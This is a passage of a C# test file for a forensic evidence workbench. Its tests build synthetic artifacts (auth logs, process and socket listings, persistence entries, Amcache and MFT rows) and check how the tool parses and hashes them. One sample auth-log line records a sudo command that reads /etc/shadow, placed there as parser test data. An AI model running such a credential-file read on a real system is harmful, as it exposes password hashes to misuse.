            const string knownAbcSha256 = "ba7816bf8f01cfea414140de5dae2223b00361a396177a9cb410ff61f20015ad";
            string dir = Path.Combine(Path.GetTempPath(), "ircol_ev_" + Guid.NewGuid().ToString("N"));
            try
            {
                Directory.CreateDirectory(dir);
                // Exactly the 3 bytes "abc" (UTF8 no BOM) so the SHA-256 is the textbook value.
                File.WriteAllText(Path.Combine(dir, "evidence.bin"), "abc", new UTF8Encoding(false));

                var em = IR_Collect.Analysis.EvidenceManifest.HashFolder(dir);
                var hit = em.Files.FirstOrDefault(x => x.RelPath != null && x.RelPath.EndsWith("evidence.bin", StringComparison.OrdinalIgnoreCase));
                if (hit == null || !string.Equals(hit.Sha256, knownAbcSha256, StringComparison.OrdinalIgnoreCase)) return false;
                if (hit.SizeBytes != 3) return false;
                if (string.IsNullOrEmpty(em.Digest)) return false;

                // The digest + manifest must flow through LoadCaseFromFolder into the summary output.
                var c = IR_Collect.Analysis.CaseManager.LoadCaseFromFolder(dir);
                if (c.EvidenceFiles == null || !c.EvidenceFiles.Any(x => string.Equals(x.Sha256, knownAbcSha256, StringComparison.OrdinalIgnoreCase))) return false;
                if (!string.Equals(c.EvidenceDigest, em.Digest, StringComparison.OrdinalIgnoreCase)) return false;

                c.FactStore = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(c);
                var payload = IR_Collect.Analysis.AnalysisCli.BuildHeadlessSummary(c);
                string json = IR_Collect.Analysis.SummaryExport.Serialize(payload);
                return json.IndexOf("evidence_digest", StringComparison.Ordinal) >= 0
                    && json.IndexOf(knownAbcSha256, StringComparison.OrdinalIgnoreCase) >= 0;
            }
            catch
            {
                return false;
            }
            finally
            {
                try { if (Directory.Exists(dir)) try { Directory.Delete(dir, true); } catch { } } catch { }
            }
        }

        // Phase 5.1: a single tool-version source of truth (read from the assembly) must be stamped into
        // the machine-readable outputs for court-admissibility (each report declares the tool that made it).
        private static bool BuildInfo_version_matches_assembly_and_is_stamped_in_outputs()
        {
            var asm = System.Reflection.Assembly.GetExecutingAssembly().GetName().Version;
            string expected = asm.Major + "." + asm.Minor + "." + asm.Build;
            if (!string.Equals(IR_Collect.BuildInfo.Version, expected, StringComparison.Ordinal)) return false;
            if (string.IsNullOrEmpty(IR_Collect.BuildInfo.Version) || IR_Collect.BuildInfo.Version == "0.0.0") return false;
            if (!string.Equals(IR_Collect.BuildInfo.ToolName, "9SEC Evidence Workbench", StringComparison.Ordinal)) return false;

            string stamp = "\"tool_version\":\"" + expected + "\"";

            var corr = IR_Collect.Analysis.CorrelationCli.BuildReport(new IR_Collect.Analysis.CaseData[0], new[] { "Path" }, null);
            if (IR_Collect.Analysis.CorrelationExport.Serialize(corr).IndexOf(stamp, StringComparison.Ordinal) < 0) return false;

            var g = IR_Collect.Analysis.GraphCli.BuildGraph(new IR_Collect.Analysis.CaseData[0], "Path", "x", 1, null);
            string gj = IR_Collect.Analysis.GraphCli.Serialize(g);
            return gj.IndexOf(stamp, StringComparison.Ordinal) >= 0
                && gj.IndexOf("\"tool_name\":\"9SEC Evidence Workbench\"", StringComparison.Ordinal) >= 0;
        }

        // Phase 3.2b: two Amcache file rows share a Publisher but have different paths. Seeding the graph
        // on a.exe's path must reach b.exe's path only at DEPTH 2 (a.exe --Publisher--> b.exe), proving
        // genuine multi-hop expansion (not just single-hop co-occurrence).
        private static bool GraphCli_multi_hop_reaches_sibling_via_shared_publisher()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_graph_" + Guid.NewGuid().ToString("N"));
            try
            {
                Directory.CreateDirectory(dir);
                File.WriteAllText(Path.Combine(dir, IR_Collect.ArtifactNames.SystemInfoTxt), "Hostname: GHOST\r\n", Encoding.UTF8);
                var parsed = new IR_Collect.Utils.AmcacheParseResult();
                parsed.Files.Add(new IR_Collect.Utils.AmcacheFileRecord
                {
                    RegistryKey = "k1", Path = "C:\\Temp\\a.exe", FileName = "a.exe",
                    Hash = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa", Publisher = "ACMECorp",
                    ProgramId = "prog1", FirstObservedTime = "2025-01-01 08:00:00"
                });
                parsed.Files.Add(new IR_Collect.Utils.AmcacheFileRecord
                {
                    RegistryKey = "k2", Path = "C:\\Temp\\b.exe", FileName = "b.exe",
                    Hash = "bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb", Publisher = "ACMECorp",
                    ProgramId = "prog2", FirstObservedTime = "2025-01-01 09:00:00"
                });
                IR_Collect.Collectors.ExecutionArtifactCsvWriter.WriteAmcacheCsvs(parsed,
                    Path.Combine(dir, IR_Collect.ArtifactNames.AmcacheProgramsCsv),
                    Path.Combine(dir, IR_Collect.ArtifactNames.AmcacheFilesCsv));

                var c = IR_Collect.Analysis.CaseManager.LoadCaseFromFolder(dir);
                c.FactStore = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(c);

                var g = IR_Collect.Analysis.GraphCli.BuildGraph(new[] { c }, "Path", "C:\\Temp\\a.exe", 2, null);
                if (g == null) return false;
                // The shared Publisher must appear at depth 1.
                bool pubAtDepth1 = g.Nodes.Any(n => string.Equals(n.Type, "Publisher", StringComparison.OrdinalIgnoreCase)
                    && n.Value != null && n.Value.IndexOf("ACMECorp", StringComparison.OrdinalIgnoreCase) >= 0 && n.Depth == 1);
                // b.exe is only reachable via the Publisher -> depth 2.
                bool siblingAtDepth2 = g.Nodes.Any(n => string.Equals(n.Type, "Path", StringComparison.OrdinalIgnoreCase)
                    && n.Value != null && n.Value.IndexOf("b.exe", StringComparison.OrdinalIgnoreCase) >= 0 && n.Depth == 2);
                if (!(pubAtDepth1 && siblingAtDepth2)) return false;

                string json = IR_Collect.Analysis.GraphCli.Serialize(g);
                return !string.IsNullOrEmpty(json) && json.IndexOf("graph_v1", StringComparison.Ordinal) >= 0;
            }
            catch
            {
                return false;
            }
            finally
            {
                try { if (Directory.Exists(dir)) try { Directory.Delete(dir, true); } catch { } } catch { }
            }
        }

        // Phase 3.1b: the deriver writes raw-hive results to CSV via ExecutionArtifactCsvWriter; this
        // proves that CSV is byte-format-compatible with the normalizer that reads it back (the exact
        // divergence risk for Amcache/ShimCache, which can't be run here without elevation). A real hive
        // can't be synthesized, so we feed the shared writer a synthetic parse result and round-trip it.
        private static bool RawArtifactCsvWriter_amcache_output_is_consumable_by_normalizer()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_amcsv_" + Guid.NewGuid().ToString("N"));
            try
            {
                Directory.CreateDirectory(dir);
                var parsed = new IR_Collect.Utils.AmcacheParseResult();
                parsed.Files.Add(new IR_Collect.Utils.AmcacheFileRecord
                {
                    RegistryKey = "Root\\InventoryApplicationFile\\evil",
                    Path = "C:\\Temp\\evil.exe",
                    FileName = "evil.exe",
                    Hash = "1111111111111111111111111111111111111111",
                    ProductName = "Evil",
                    Publisher = "ACME",
                    ProgramId = "0000abcd",
                    FirstObservedTime = "2025-01-03 08:00:00",
                    ExecutedTime = "2025-01-03 09:00:00"
                });
                string progCsv = Path.Combine(dir, IR_Collect.ArtifactNames.AmcacheProgramsCsv);
                string fileCsv = Path.Combine(dir, IR_Collect.ArtifactNames.AmcacheFilesCsv);
                IR_Collect.Collectors.ExecutionArtifactCsvWriter.WriteAmcacheCsvs(parsed, progCsv, fileCsv);

                var facts = IR_Collect.Analysis.Correlation.Normalizers.AmcacheNormalizer.ToFacts(progCsv, fileCsv);
                if (facts == null || facts.Count < 1) return false;
                // The round-tripped file row must surface its path + sha1 hash as entities.
                bool hasPath = facts.Any(f => f.EntityRefs != null && f.EntityRefs.Any(e =>
                    string.Equals(e.Value, "C:\\Temp\\evil.exe", StringComparison.OrdinalIgnoreCase)));
                bool hasHash = facts.Any(f => f.EntityRefs != null && f.EntityRefs.Any(e =>
                    e.Value != null && e.Value.IndexOf("1111111111111111111111111111111111111111", StringComparison.OrdinalIgnoreCase) >= 0));
                return hasPath && hasHash;
            }
            catch
            {
                return false;
            }
            finally
            {
                try { if (Directory.Exists(dir)) try { Directory.Delete(dir, true); } catch { } } catch { }
            }
        }

        // Phase 3.1: ingest an arbitrary folder of already-collected artifacts (no ZIP, no live host),
        // run the real facts pipeline, and emit a headless summary. Uses an mft_preview.csv so the MFT
        // normalizer produces facts deterministically without needing a real hive/ESE sample.
        private static bool AnalyzeFolder_ingests_artifacts_and_builds_summary()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_analyze_" + Guid.NewGuid().ToString("N"));
            try
            {
                Directory.CreateDirectory(dir);
                File.WriteAllText(Path.Combine(dir, IR_Collect.ArtifactNames.SystemInfoTxt),
                    "Hostname: TESTHOST\r\nOS: Windows\r\n", Encoding.UTF8);
                // mft_preview.csv: header + one row with >=14 columns (FullPath at [4], StdCreated at [6]).
                var csv = new StringBuilder();
                csv.AppendLine("RecordNumber,InUse,IsDir,FileName,FullPath,Size,StdCreated,StdModified,StdMftModified,StdAccessed,FnCreated,FnModified,FnMftModified,FnAccessed");
                csv.AppendLine("42,True,False,evil.exe,C:\\Temp\\evil.exe,1024,2025-01-02 10:00:00,2025-01-02 10:00:00,2025-01-02 10:00:00,2025-01-02 10:00:00,,,,");
                File.WriteAllText(Path.Combine(dir, IR_Collect.ArtifactNames.MftPreviewCsv), csv.ToString(), Encoding.UTF8);

                var c = IR_Collect.Analysis.CaseManager.LoadCaseFromFolder(dir);
                if (c == null) return false;
                if (!string.Equals(c.Hostname, "TESTHOST", StringComparison.Ordinal)) return false;
                if (c.MftEntries == null || c.MftEntries.Count < 1) return false;
                // Note: mft_preview.csv and system_info.txt are consumed/skipped by the scan (the MFT
                // preview becomes MftEntries), so they are intentionally NOT in the Artifacts dict.

                var store = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(c);
                c.FactStore = store;
                if (store == null || store.Facts == null || store.Facts.Count < 1) return false; // MFT facts

                var payload = IR_Collect.Analysis.AnalysisCli.BuildHeadlessSummary(c);
                if (payload == null || payload.FactCount < 1) return false;
                if (!string.Equals(payload.ExportSchema, "summary_v3", StringComparison.Ordinal)) return false;

                string json = IR_Collect.Analysis.SummaryExport.Serialize(payload);
                return !string.IsNullOrEmpty(json)
                    && json.IndexOf("summary_v3", StringComparison.Ordinal) >= 0
                    && json.IndexOf("TESTHOST", StringComparison.Ordinal) >= 0;
            }
            catch
            {
                return false;
            }
            finally
            {
                try { if (Directory.Exists(dir)) try { Directory.Delete(dir, true); } catch { } } catch { }
            }
        }

        private static bool AnalyzeFolder_readonly_workspace_rejects_forged_canonical_and_stabilizes_digest()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_readonly_" + Guid.NewGuid().ToString("N"));
            CaseData first = null;
            CaseData second = null;
            try
            {
                string etc = Path.Combine(dir, "[root]", "etc");
                Directory.CreateDirectory(etc);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-28 12:00:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-28 12:00:00 +0000 INF Hostname: UAC-READONLY-01\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(etc, "passwd"),
                    "real-user:x:1001:1001:Real User:/home/real-user:/bin/bash\r\n",
                    new UTF8Encoding(false));

                string forgedPath = Path.Combine(dir, ArtifactNames.UacAccountsCsv);
                string forgedContent =
                    "RecordType,Name,Id,PrimaryGroupId,Home,Shell,Members,PasswordState,Description,SourcePath\r\n" +
                    "User,forged-user,0,0,/root,/bin/sh,,set,forged,forged.csv\r\n";
                File.WriteAllText(forgedPath, forgedContent, new UTF8Encoding(false));

                EvidenceManifestResult before = EvidenceManifest.HashFolder(dir);
                first = CaseManager.LoadCaseFromFolder(dir);
                EvidenceManifestResult afterFirst = EvidenceManifest.HashFolder(dir);
                if (first == null || !string.Equals(before.Digest, afterFirst.Digest, StringComparison.Ordinal))
                    return false;
                if (first.LoadWarnings == null || !first.LoadWarnings.Any(x =>
                    x.IndexOf("not trusted", StringComparison.OrdinalIgnoreCase) >= 0))
                    return false;
                if (!string.Equals(File.ReadAllText(forgedPath), forgedContent, StringComparison.Ordinal))
                    return false;
                if (string.IsNullOrEmpty(first.AnalysisPath) ||
                    CaseManager.IsPathUnderRoot(first.AnalysisPath, dir))
                    return false;

                string accountsPath = CaseManager.ResolveArtifactPath(first, ArtifactNames.UacAccountsCsv);
                if (string.IsNullOrEmpty(accountsPath) || !File.Exists(accountsPath) ||
                    !CaseManager.IsPathUnderRoot(accountsPath, first.AnalysisPath))
                    return false;
                string canonical = File.ReadAllText(accountsPath);
                if (canonical.IndexOf("real-user", StringComparison.Ordinal) < 0 ||
                    canonical.IndexOf("forged-user", StringComparison.Ordinal) >= 0)
                    return false;

                FactStore store = FactStore.BuildFromCase(first);
                bool hasReal = store.Facts.Any(f =>
                    string.Equals(f.Source, UacAccountNormalizer.SourceName, StringComparison.Ordinal) &&
                    HasEntity(f, "User", "real-user"));
                bool hasForged = store.Facts.Any(f =>
                    string.Equals(f.Source, UacAccountNormalizer.SourceName, StringComparison.Ordinal) &&
                    HasEntity(f, "User", "forged-user"));
                if (!hasReal || hasForged)
                    return false;

                string workspaceManifest = CaseManager.ResolveArtifactPath(first,
                    ArtifactNames.AnalysisWorkspaceManifestJson);
                if (string.IsNullOrEmpty(workspaceManifest) || !File.Exists(workspaceManifest))
                    return false;
                string manifestJson = File.ReadAllText(workspaceManifest);
                if (manifestJson.IndexOf("\"source_read_only\":true", StringComparison.OrdinalIgnoreCase) < 0 ||
                    manifestJson.IndexOf(ArtifactNames.UacAccountsCsv, StringComparison.OrdinalIgnoreCase) < 0 ||
                    manifestJson.IndexOf(EvidenceManifest.ComputeSha256(accountsPath),
                        StringComparison.OrdinalIgnoreCase) < 0)
                    return false;

                second = CaseManager.LoadCaseFromFolder(dir);
                EvidenceManifestResult afterSecond = EvidenceManifest.HashFolder(dir);
                return second != null &&
                    string.Equals(first.EvidenceDigest, second.EvidenceDigest, StringComparison.Ordinal) &&
                    string.Equals(before.Digest, afterSecond.Digest, StringComparison.Ordinal);
            }
            finally
            {
                if (first != null) CaseManager.RemoveCase(first);
                if (second != null) CaseManager.RemoveCase(second);
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_process_snapshot_derives_canonical_process_csv()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_" + Guid.NewGuid().ToString("N"));
            try
            {
                string procDir = Path.Combine(dir, "live_response", "process");
                Directory.CreateDirectory(procDir);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-26 15:30:00 +0000 INF Operating system: linux\r\n" +
                    "2026-07-26 15:30:00 +0000 INF System architecture: x86_64\r\n" +
                    "2026-07-26 15:30:00 +0000 INF Hostname: UAC-LNX-01\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(procDir, "ps_-eo_pid_user_etime_args.txt"),
                    "2026-07-26 15:30:00\r\n" +
                    "PID USER ELAPSED COMMAND\r\n" +
                    "1 root 2-03:04:05 /sbin/init splash\r\n" +
                    "4242 www-data 00:10 /usr/sbin/nginx -g daemon off;\r\n",
                    new UTF8Encoding(false));

                var c = IR_Collect.Analysis.CaseManager.LoadCaseFromFolder(dir);
                if (c == null) return false;
                if (!string.Equals(c.Hostname, "UAC-LNX-01", StringComparison.Ordinal)) return false;

                string sysInfo = IR_Collect.Analysis.CaseManager.ResolveArtifactPath(c, IR_Collect.ArtifactNames.SystemInfoTxt);
                string processCsv = IR_Collect.Analysis.CaseManager.ResolveArtifactPath(c, IR_Collect.ArtifactNames.ProcessListCsv);
                if (!File.Exists(sysInfo) || !File.Exists(processCsv)) return false;

                var store = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(c);
                if (store == null || store.Facts == null || store.Facts.Count < 2) return false;

                Fact nginx = store.Facts.FirstOrDefault(f =>
                    f != null &&
                    string.Equals(f.Source, ProcessNormalizer.SourceName, StringComparison.Ordinal) &&
                    HasEntity(f, "Path", "/usr/sbin/nginx"));
                if (nginx == null) return false;
                if (!HasEntity(nginx, "User", "www-data")) return false;
                if (!HasEntity(nginx, "CommandLine", "/usr/sbin/nginx -g daemon off;")) return false;
                if (nginx.Time.Year != 2026 || nginx.Time.Month != 7 || nginx.Time.Day != 26) return false;

                return c.Artifacts != null &&
                    c.Artifacts.Keys.Any(k => string.Equals(Path.GetFileName(k), IR_Collect.ArtifactNames.ProcessListCsv, StringComparison.OrdinalIgnoreCase));
            }
            catch
            {
                return false;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_bodyfile_derives_activity_timeline()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_body_" + Guid.NewGuid().ToString("N"));
            try
            {
                Directory.CreateDirectory(Path.Combine(dir, "bodyfile"));
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-26 15:30:00 +0000 INF Hostname: UAC-MAC-01\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(dir, "bodyfile", "bodyfile.txt"),
                    "0|/Users/alice/.ssh/authorized_keys|128|rwxr-xr-x|501|20|512|1717200000|1717203600|1717207200|1717196400\r\n" +
                    "0|/var/log/system.log|256|rw-r--r--|0|0|4096|0|1717210000|1717213600|0\r\n",
                    new UTF8Encoding(false));

                var c = IR_Collect.Analysis.CaseManager.LoadCaseFromFolder(dir);
                if (c == null) return false;

                string timelineCsv = IR_Collect.Analysis.CaseManager.ResolveArtifactPath(c, IR_Collect.ArtifactNames.ActivityTimelineCsv);
                if (!File.Exists(timelineCsv)) return false;

                var store = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(c);
                if (store == null || store.Facts == null || store.Facts.Count < 4) return false;

                Fact created = store.Facts.FirstOrDefault(f =>
                    f != null &&
                    string.Equals(f.Source, "Bodyfile", StringComparison.Ordinal) &&
                    string.Equals(f.Action, "Created", StringComparison.Ordinal) &&
                    HasEntity(f, "Path", "/Users/alice/.ssh/authorized_keys"));
                if (created == null) return false;
                if (!string.Equals(created.TimeKind, FactTimeMetadata.MetadataTimeKind, StringComparison.Ordinal)) return false;
                if (!string.Equals(created.TimeConfidence, FactTimeMetadata.MediumConfidence, StringComparison.Ordinal)) return false;
                if ((created.Details ?? "").IndexOf("inode=128", StringComparison.OrdinalIgnoreCase) < 0) return false;
                if ((created.Details ?? "").IndexOf("uid=501", StringComparison.OrdinalIgnoreCase) < 0) return false;

                Fact metadataChanged = store.Facts.FirstOrDefault(f =>
                    f != null &&
                    string.Equals(f.Source, "Bodyfile", StringComparison.Ordinal) &&
                    string.Equals(f.Action, "MetadataChanged", StringComparison.Ordinal) &&
                    HasEntity(f, "Path", "/var/log/system.log"));
                if (metadataChanged == null) return false;
                if (metadataChanged.Time.Year != 2024) return false;

                return true;
            }
            catch
            {
                return false;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_auth_log_derives_structured_auth_facts()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_auth_" + Guid.NewGuid().ToString("N"));
            try
            {
                string authDir = Path.Combine(dir, "[root]", "var", "log");
                Directory.CreateDirectory(authDir);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-26 15:30:00 +0000 INF Operating system: linux\r\n" +
                    "2026-07-26 15:30:00 +0000 INF Hostname: UAC-AUTH-01\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(authDir, "auth.log"),
                    "Jul 26 15:20:01 uac-host sshd[111]: Failed password for invalid user backup from 203.0.113.50 port 51123 ssh2\r\n" +
                    "Jul 26 15:21:22 uac-host sudo[222]: alice : TTY=pts/0 ; PWD=/home/alice ; USER=root ; COMMAND=/usr/bin/id\r\n" +
                    "Jul 26 15:21:23 uac-host sudo[223]: webadmin : PWD=/home/webadmin ; USER=root ; COMMAND=/usr/bin/cat /etc/shadow\r\n" +
                    "Jul 26 15:22:33 uac-host sshd[333]: Accepted publickey for bob from vpn.example.com port 61234 ssh2\r\n" +
                    "Jul 26 15:23:44 uac-host sshd-session[77]: Accepted publickey for carol from 192.0.2.7 port 4444 ssh2\r\n",
                    new UTF8Encoding(false));

                var c = IR_Collect.Analysis.CaseManager.LoadCaseFromFolder(dir);
                if (c == null) return false;
                if (!string.Equals(c.Hostname, "UAC-AUTH-01", StringComparison.Ordinal)) return false;

                string authCsv = IR_Collect.Analysis.CaseManager.ResolveArtifactPath(c, IR_Collect.ArtifactNames.UacAuthEventsCsv);
                if (!File.Exists(authCsv)) return false;

                var store = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(c);
                if (store == null || store.Facts == null || store.Facts.Count < 4) return false;

                Fact failed = store.Facts.FirstOrDefault(f =>
                    f != null &&
                    string.Equals(f.Source, UacAuthEventNormalizer.SourceName, StringComparison.Ordinal) &&
                    string.Equals(f.Action, "SshLoginFailed", StringComparison.Ordinal) &&
                    HasEntity(f, "TargetUser", "backup"));
                if (failed == null) return false;
                if (!HasEntity(failed, "RemoteIP", "203.0.113.50")) return false;
                if (failed.Time.Year != 2026 || failed.Time.Month != 7 || failed.Time.Day != 26) return false;

                Fact sudo = store.Facts.FirstOrDefault(f =>
                    f != null &&
                    string.Equals(f.Source, UacAuthEventNormalizer.SourceName, StringComparison.Ordinal) &&
                    string.Equals(f.Action, "SudoCommand", StringComparison.Ordinal) &&
                    HasEntity(f, "User", "alice"));
                if (sudo == null) return false;
                if (!HasEntity(sudo, "TargetUser", "root")) return false;
                if (!HasEntity(sudo, "Terminal", "pts/0")) return false;
                if (!HasEntity(sudo, "CommandLine", "/usr/bin/id")) return false;

                Fact noTty = store.Facts.FirstOrDefault(f =>
                    f != null && f.Source == UacAuthEventNormalizer.SourceName &&
                    f.Action == "SudoCommand" && HasEntity(f, "User", "webadmin"));
                if (noTty == null || !HasEntity(noTty, "TargetUser", "root") ||
                    !HasEntity(noTty, "CommandLine", "/usr/bin/cat /etc/shadow")) return false;
                if (noTty.EntityRefs.Any(e => e != null &&
                    string.Equals(e.Type, "Terminal", StringComparison.OrdinalIgnoreCase))) return false;

                Fact accepted = store.Facts.FirstOrDefault(f =>
                    f != null &&
                    string.Equals(f.Source, UacAuthEventNormalizer.SourceName, StringComparison.Ordinal) &&
                    string.Equals(f.Action, "SshLoginAccepted", StringComparison.Ordinal) &&
                    HasEntity(f, "TargetUser", "bob"));
                if (accepted == null) return false;
                if (!HasEntity(accepted, "RemoteName", "vpn.example.com")) return false;

                Fact carol = store.Facts.FirstOrDefault(f =>
                    f != null &&
                    string.Equals(f.Source, UacAuthEventNormalizer.SourceName, StringComparison.Ordinal) &&
                    string.Equals(f.Action, "SshLoginAccepted", StringComparison.Ordinal) &&
                    HasEntity(f, "TargetUser", "carol"));
                if (carol == null || !HasEntity(carol, "RemoteIP", "192.0.2.7")) return false;

                return c.Artifacts != null &&
                    c.Artifacts.Keys.Any(k => string.Equals(Path.GetFileName(k), IR_Collect.ArtifactNames.UacAuthEventsCsv, StringComparison.OrdinalIgnoreCase));
            }
            catch
            {
                return false;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_network_snapshot_derives_network_connection_facts()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_net_" + Guid.NewGuid().ToString("N"));
            try
            {
                string networkDir = Path.Combine(dir, "live_response", "network");
                Directory.CreateDirectory(networkDir);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-26 15:30:00 +0000 INF Operating system: linux\r\n" +
                    "2026-07-26 15:30:00 +0000 INF Hostname: UAC-NET-01\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(networkDir, "ss_-tulpen.txt"),
                    "2026-07-26 15:30:00\r\n" +
                    "Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\r\n" +
                    "tcp LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:((\"sshd\",pid=123,fd=3))\r\n" +
                    "tcp ESTAB 0 0 10.0.0.5:22 203.0.113.50:54444 users:((\"sshd\",pid=123,fd=4))\r\n" +
                    "udp UNCONN 0 0 [::1]:323 *:* users:((\"chronyd\",pid=77,fd=5))\r\n",
                    new UTF8Encoding(false));

                var c = IR_Collect.Analysis.CaseManager.LoadCaseFromFolder(dir);
                if (c == null) return false;
                if (!string.Equals(c.Hostname, "UAC-NET-01", StringComparison.Ordinal)) return false;

                string networkCsv = IR_Collect.Analysis.CaseManager.ResolveArtifactPath(c, IR_Collect.ArtifactNames.UacNetworkConnectionsCsv);
                if (!File.Exists(networkCsv)) return false;

                var store = IR_Collect.Analysis.Correlation.FactStore.BuildFromCase(c);
                if (store == null || store.Facts == null || store.Facts.Count < 3) return false;

                Fact listener = store.Facts.FirstOrDefault(f =>
                    f != null &&
                    string.Equals(f.Source, UacNetworkConnectionNormalizer.SourceName, StringComparison.Ordinal) &&
                    string.Equals(f.Action, "ListenerObserved", StringComparison.Ordinal) &&
                    HasEntity(f, "ProcessId", "123"));
                if (listener == null) return false;
                if (!HasEntity(listener, "ProcessName", "sshd")) return false;
                if (!HasEntity(listener, "LocalPort", "22")) return false;
                if (!string.Equals(listener.TimeKind, FactTimeMetadata.ObservedTimeKind, StringComparison.Ordinal)) return false;

                Fact connection = store.Facts.FirstOrDefault(f =>
                    f != null &&
                    string.Equals(f.Source, UacNetworkConnectionNormalizer.SourceName, StringComparison.Ordinal) &&
                    string.Equals(f.Action, "ConnectionObserved", StringComparison.Ordinal) &&
                    HasEntity(f, "RemoteIP", "203.0.113.50"));
                if (connection == null) return false;
                if (!HasEntity(connection, "ProcessName", "sshd")) return false;
                if (!HasEntity(connection, "RemotePort", "54444")) return false;
                if (connection.Time.Year != 2026 || connection.Time.Month != 7 || connection.Time.Day != 26) return false;

                Fact udp = store.Facts.FirstOrDefault(f =>
                    f != null &&
                    string.Equals(f.Source, UacNetworkConnectionNormalizer.SourceName, StringComparison.Ordinal) &&
                    HasEntity(f, "ProcessName", "chronyd"));
                if (udp == null) return false;

                return c.Artifacts != null &&
                    c.Artifacts.Keys.Any(k => string.Equals(Path.GetFileName(k), IR_Collect.ArtifactNames.UacNetworkConnectionsCsv, StringComparison.OrdinalIgnoreCase));
            }
            catch
            {
                return false;
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_persistence_derives_linux_macos_facts()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_persist_" + Guid.NewGuid().ToString("N"));
            try
            {
                string root = Path.Combine(dir, "[root]");
                string cronDir = Path.Combine(root, "etc", "cron.d");
                string systemdDir = Path.Combine(root, "etc", "systemd", "system");
                string sshDir = Path.Combine(root, "home", "alice", ".ssh");
                string launchDaemonDir = Path.Combine(root, "Library", "LaunchDaemons");
                string launchAgentDir = Path.Combine(root, "Library", "LaunchAgents");
                Directory.CreateDirectory(cronDir);
                Directory.CreateDirectory(systemdDir);
                Directory.CreateDirectory(sshDir);
                Directory.CreateDirectory(launchDaemonDir);
                Directory.CreateDirectory(launchAgentDir);

                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-27 01:00:00 +0000 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-27 01:00:00 +0000 INF Operating system: linux\r\n" +
                    "2026-07-27 01:00:00 +0000 INF Hostname: UAC-PERSIST-01\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(cronDir, "update-agent"),
                    "*/5 * * * * root /usr/local/bin/update-agent --quiet\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(systemdDir, "update-agent.service"),
                    "[Unit]\r\nDescription=Update Agent\r\n" +
                    "[Service]\r\nUser=svc-update\r\nExecStart=/opt/update-agent/bin/agent --poll\r\n" +
                    "[Install]\r\nWantedBy=multi-user.target\r\n",
                    new UTF8Encoding(false));

                string publicKeyMaterial = Convert.ToBase64String(Encoding.ASCII.GetBytes("synthetic-public-key-blob"));
                File.WriteAllText(Path.Combine(sshDir, "authorized_keys"),
                    "command=\"echo ssh-rsa not-a-key\",restrict ssh-ed25519 " + publicKeyMaterial + " alice@test\r\n",
                    new UTF8Encoding(false));

                File.WriteAllText(Path.Combine(launchDaemonDir, "com.example.sync.plist"),
                    "<?xml version=\"1.0\" encoding=\"UTF-8\"?>\r\n" +
                    "<!DOCTYPE plist PUBLIC \"-//Apple//DTD PLIST 1.0//EN\" \"http://www.apple.com/DTDs/PropertyList-1.0.dtd\">\r\n" +
                    "<plist version=\"1.0\"><dict>" +
                    "<key>Label</key><string>com.example.sync</string>" +
                    "<key>ProgramArguments</key><array><string>/Library/Example/sync</string><string>--daemon</string></array>" +
                    "<key>RunAtLoad</key><true/>" +
                    "<key>UserName</key><string>root</string>" +
                    "</dict></plist>",
                    new UTF8Encoding(false));
                File.WriteAllBytes(Path.Combine(launchAgentDir, "com.example.binary.plist"),
                    Convert.FromBase64String(
                        "YnBsaXN0MDDXAQIDBAUGBwgJCg0ODxBYRGlzYWJsZWRVTGFiZWxfEBBQcm9ncmFtQXJndW1lbnRzWVJ1bkF0TG9hZF1TdGFydEludGVydmFsWFVzZXJOYW1lXxAQV29ya2luZ0RpcmVjdG9yeQhfEBJjb20uZXhhbXBsZS5iaW5hcnmiCwxfEBwvTGlicmFyeS9FeGFtcGxlL2JpbmFyeS1zeW5jWC0tZGFlbW9uCREBLFRyb290XxAQL0xpYnJhcnkvRXhhbXBsZQgXICY5Q1FabW6DhqWur7K3AAAAAAAAAQEAAAAAAAAAEQAAAAAAAAAAAAAAAAAAAMo="));
                File.WriteAllBytes(Path.Combine(launchAgentDir, "com.example.corrupt.plist"),
                    Encoding.ASCII.GetBytes("bplist00synthetic"));

                CaseData c = CaseManager.LoadCaseFromFolder(dir);
